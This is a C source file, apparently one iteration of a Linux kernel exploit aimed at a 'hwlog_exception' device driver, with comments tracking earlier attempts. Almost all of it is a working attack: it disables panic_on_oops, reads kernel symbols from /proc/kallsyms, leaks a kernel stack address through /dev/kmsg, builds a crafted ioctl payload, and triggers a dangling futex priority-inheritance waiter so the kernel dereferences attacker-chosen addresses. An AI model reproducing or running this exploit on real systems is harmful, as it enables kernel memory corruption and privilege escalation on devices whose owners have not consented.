/* v5: mirror selfmutex's exact ordering, but with A = stack + 0x3870.
 *
 * selfmutex (which DID crash at S+0x3870) proves the dangling pi_blocked_on
 * survives the blocked thread's timeout+cleanup, so round 15's "structural
 * contradiction" was wrong.  What selfmutex did, in order:
 *
 *   T (blocked)  : locks inner, waits on park (REQUEUE_PI -> target), 1s timeout
 *   owner        : locks target, then blocks taking inner
 *   main         : CMP_REQUEUE_PI(park -> target)  -> -EDEADLK
 *   main         : sets go
 *   T            : returns from futex (ETIMEDOUT), does ioctl(0xad01)
 *   main         : sched_setattr(T's tid)  -> walk dereferences A
 *
 * In v5 the same shape runs inside a freshly forked child C2 whose kernel stack
 * is assumed to be the leaked s1 (slab reuse).  A = s1 + 0x3870.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/sysmacros.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif

#define EREC_WRITE_EVENT 0xad01
#define WAITER_OFF       0x380
#define BUF_BASE_OFF     0x3870

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target;
static volatile int g_tid, g_ready, g_go, g_did_ioctl;
static int g_fd = -1;
static unsigned char g_buf[1288] __attribute__((aligned(64)));

static void *thread_owner(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    usleep(20000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);   /* blocks: T owns inner */
    return NULL;
}

static void *thread_T(void *p)
{
    (void)p;
    g_tid = (int)syscall(__NR_gettid);
    *inner = 0;
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    g_ready = 1;

    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += 1;                                   /* short, like selfmutex */
    futex6(park, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME, 0, &ts, target, 0);

    while (!g_go) __asm__ __volatile__("yield" ::: "memory");
    ioctl(g_fd, EREC_WRITE_EVENT, g_buf);
    g_did_ioctl = 1;
    for (;;) __asm__ __volatile__("yield" ::: "memory");
    return NULL;
}

static unsigned long long ksym(const char *name)
{
    FILE *f = fopen("/proc/kallsyms", "r");
    if (!f) return 0;
    char line[1024], type, sym[512];
    unsigned long long a, found = 0;
    while (fgets(line, sizeof line, f)) {
        if (sscanf(line, "%llx %c %511s", &a, &type, sym) != 3) continue;
        if (!strcmp(sym, name)) { found = a; break; }
    }
    fclose(f);
    return found;
}

static uint64_t read_stack_leak(int timeout_ms)
{
    int fd = open("/dev/kmsg", O_RDONLY | O_NONBLOCK);
    if (fd < 0) return 0;
    char b[8192];
    uint64_t found = 0;
    for (int i = 0; i < 400000 && timeout_ms > 0; i++) {
        ssize_t n = read(fd, b, sizeof b - 1);
        if (n <= 0) { if (errno == EAGAIN) { usleep(1000); timeout_ms--; continue; } break; }
        b[n] = 0;
        char *p = strstr(b, "task.stack: ");
        if (p) found = strtoull(p + 12, NULL, 16);
    }
    close(fd);
    return found;
}

/* Run the whole selfmutex shape inside one process. `s1` is the stack we
 * believe this process's MAIN thread has. */
static void run_shape(uint64_t s1, unsigned long long init_task, unsigned long long pt)
{
    uint64_t A = s1 + BUF_BASE_OFF;
    uint64_t x27 = pt - 0x18;

    memset(g_buf, 0, sizeof g_buf);
    *(uint64_t *)(g_buf + 0x10) = x27;
    *(uint64_t *)(g_buf + 0x18) = init_task;
    *(uint64_t *)(g_buf + WAITER_OFF + 0x38) = A;
    *(uint32_t *)(g_buf + WAITER_OFF + 0x40) = 139;
    printf("[v5] A=%#llx x27=%#llx\n", (unsigned long long)A, (unsigned long long)x27);
    fflush(stdout);

    void *pg = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2;

    FILE *f = fopen("/proc/misc", "r");
    int minor = -1;
    if (f) { char l[256]; while (fgets(l, sizeof l, f))
             if (strstr(l, "hwlog_exception")) sscanf(l, "%d", &minor); fclose(f); }
    if (minor < 0) _exit(3);
    mknod("/tmp/hwlog_exc", S_IFCHR|0666, makedev(10, minor));
    g_fd = open("/tmp/hwlog_exc", O_RDWR);
    if (g_fd < 0) _exit(4);

    pthread_t t, o;
    pthread_create(&o, NULL, thread_owner, NULL);
    pthread_create(&t, NULL, thread_T, NULL);
    while (!g_ready) sched_yield();
    usleep(40000);
    long r = futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);
    printf("[v5] requeue=%ld errno=%d (%s)\n", r, errno, strerror(errno));
    fflush(stdout);

    g_go = 1;
    for (int i = 0; i < 600 && !g_did_ioctl; i++) usleep(5000);
    printf("[v5] ioctl done=%d, walking T (tid %d)\n", g_did_ioctl, g_tid);
    fflush(stdout);

    struct { uint32_t size, pol; uint64_t fl; int32_t nice; uint32_t prio;
             uint64_t rt, dl, per; } a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a; a.pol = SCHED_NORMAL; a.nice = 19;
    syscall(__NR_sched_setattr, g_tid, &a, 0);
    printf("[v5] survived sched_setattr\n"); fflush(stdout);
    for (;;) pause();
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    int sfd = open("/proc/sys/kernel/panic_on_oops", O_WRONLY);
    if (sfd >= 0) { write(sfd, "0\n", 2); close(sfd); }
    sfd = open("/proc/sys/kernel/print-fatal-signals", O_WRONLY);
    if (sfd >= 0) { write(sfd, "1\n", 2); close(sfd); }

    unsigned long long init_task = ksym("init_task");
    unsigned long long pt = ksym("panic_timeout");

    /* child mode: argv[1] = hex stack */
    if (argc > 1) {
        uint64_t s1 = strtoull(argv[1], NULL, 16);
        run_shape(s1, init_task, pt);
        _exit(0);
    }

    printf("[v5] init_task=%#llx panic_timeout=%#llx\n", init_task, pt);
    fflush(stdout);

    /* leak a child stack */
    pid_t c1 = fork();
    if (c1 == 0) { volatile int *p = (volatile int *)0x12345000; *p = 1; _exit(0); }
    uint64_t s1 = 0;
    for (int i = 0; i < 200 && !s1; i++) { s1 = read_stack_leak(100); if (!s1) usleep(20000); }
    int st; waitpid(c1, &st, 0);
    printf("[v5] leaked stack = %#llx\n", (unsigned long long)s1);
    if (!s1) return 1;
    fflush(stdout);

    /* C2 re-execs itself in child mode with the stack guess */
    char hex[32];
    snprintf(hex, sizeof hex, "%llx", (unsigned long long)s1);
    pid_t c2 = fork();
    if (c2 == 0) {
        execl("/exploit", "exploit", hex, (char *)NULL);
        _exit(9);
    }
    int died = 0;
    for (int i = 0; i < 120; i++) {
        int s2 = 0;
        if (waitpid(c2, &s2, WNOHANG) == c2) { died = 1; st = s2; break; }
        usleep(100000);
    }
    printf("[v5] child %s", died ? "exited" : "alive after 12s\n");
    if (died) printf(" status=%#x sig=%d\n", st, WIFSIGNALED(st) ? WTERMSIG(st) : 0);
    if (!died) kill(c2, SIGKILL);
    waitpid(c2, &st, 0);
    printf("[v5] done\n");
    return 0;
}
